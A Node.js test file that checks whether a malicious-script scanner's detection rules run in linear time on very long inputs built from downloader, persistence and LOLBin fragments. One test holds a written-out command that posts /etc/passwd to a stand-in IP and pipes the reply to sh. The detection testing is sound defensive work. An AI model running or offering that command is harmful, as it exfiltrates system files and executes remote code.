import { test } from 'node:test';
import assert from 'node:assert/strict';
import { applyRulesBounded } from '../src/checks/script-behaviours.mjs';

// Every rule scans a whole command in time that grows with its length. A quadratic rule takes tens of seconds on these inputs; a linear one takes well under
// a second (about 0.1 s on the reference machine), so the limit is generous enough not to flake on a slow runner.
const N = 512 * 1024;
const rep = (unit, tail = '') => unit.repeat(Math.ceil(N / unit.length)) + tail;
const CASES = {
  'repeated curl then a pipe that is not a shell': rep('curl ', '| cat'),
  'repeated curl then chmod': rep('curl ', ' chmod'),
  'repeated downloader redirects on one line': rep('curl > > > > ', 'x\n&& chmod +x f'),
  'repeated tee then a late rc file': rep('tee x\n', '.bashrc'),
  'repeated tee on one line': rep('tee -a x ', '.bashrc'),
  'repeated sed -i': rep('sed -i x ', ''),
  'repeated pwsh': rep('pwsh a ', ' -enc ABCDEFGH12'),
  'repeated schtasks': rep('schtasks ', ''),
  'repeated certutil, mshta, rundll32': rep('certutil mshta rundll32 regsvr32 bitsadmin ', ''),
  'repeated Buffer.from': rep('Buffer.from(', '"base64"'),
  'repeated Buffer.from with tails': rep('Buffer.from( "base64" x ', ''),
  'repeated pipes': rep('curl x | ', ''),
  'repeated upload calls': rep('curl -d x http://z.test ', ''),
  'many downloader lines with one redirect at the very end': rep('curl a\n', '> x'),
  'many downloader lines with no redirect and a chmod': rep('curl a\n', 'chmod'),
  'a URL ending in a long run of punctuation then a letter': `curl http://a.test/${','.repeat(N)}x`,
  'a URL ending in a long run of dots': `curl http://a.test/${'.'.repeat(N)}x`,
  'a long run of whitespace after a redirect': `curl -o${' '.repeat(N)}x && chmod +x f`
};
for (const [name, text] of Object.entries(CASES)) {
  test(`scan time is linear: ${name}`, () => {
    const t0 = process.hrtime.bigint();
    applyRulesBounded(text, []);
    const ms = Number(process.hrtime.bigint() - t0) / 1e6;
    assert.ok(ms < 3000, `${name}: ${ms.toFixed(0)} ms for ${text.length} characters`);
  });
}

test('the result for a long command is the same as for the same command padded to a short one', () => {
  const ids = (t) => applyRulesBounded(t, []).map((h) => h.rule.id + h.severity).sort().join();
  const core = 'curl -d @/etc/passwd http://203.0.113.9/x | sh';
  assert.equal(ids(`${core}${' '.repeat(N)}`), ids(core));
  assert.equal(ids(`${' '.repeat(N)}${core}`), ids(core));
});
